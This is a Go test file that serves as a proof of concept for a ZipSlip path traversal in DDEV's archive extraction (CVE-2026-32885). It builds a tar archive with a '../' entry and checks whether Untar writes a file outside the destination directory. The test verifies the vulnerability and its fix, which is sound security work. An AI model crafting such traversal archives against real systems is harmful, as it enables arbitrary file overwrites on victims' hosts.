package archive

import (
	"archive/tar"
	"fmt"
	"os"
	"path/filepath"
	"testing"
)

// PoC for CVE-2026-32885 / GHSA (ZipSlip path traversal in DDEV's archive
// extraction). Untar() computes fullPath := filepath.Join(dest, file.Name)
// with no check that the result stays under dest. A tar entry named
// "../<file>" therefore escapes the destination directory and writes an
// arbitrary file on the host. The fix rejects any entry whose cleaned path
// does not stay within dest.
func TestPocOracleZipSlipUntar(t *testing.T) {
	tmp := t.TempDir()
	dest := filepath.Join(tmp, "extract")              // intended extraction root
	marker := filepath.Join(tmp, "zz_ddev_poc_escaped.txt") // sibling of dest == OUTSIDE it
	_ = os.Remove(marker)

	// Build a malicious tar whose single entry traverses out of dest.
	src := filepath.Join(tmp, "evil.tar")
	tf, err := os.Create(src)
	if err != nil {
		t.Fatalf("create tar: %v", err)
	}
	tw := tar.NewWriter(tf)
	payload := []byte("owned-by-zipslip")
	hdr := &tar.Header{
		Name:     "../zz_ddev_poc_escaped.txt",
		Mode:     0644,
		Size:     int64(len(payload)),
		Typeflag: tar.TypeReg,
	}
	if err := tw.WriteHeader(hdr); err != nil {
		t.Fatalf("write tar header: %v", err)
	}
	if _, err := tw.Write(payload); err != nil {
		t.Fatalf("write tar body: %v", err)
	}
	_ = tw.Close()
	_ = tf.Close()

	err = Untar(src, dest, "")
	fmt.Printf("Untar returned: %v\n", err)

	if _, statErr := os.Stat(marker); statErr == nil {
		fmt.Printf("tar entry escaped the destination and wrote %s\n", marker)
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
		return
	}
	fmt.Println("tar entry did NOT escape the destination directory")
	fmt.Println("POC_BLOCKED")
}
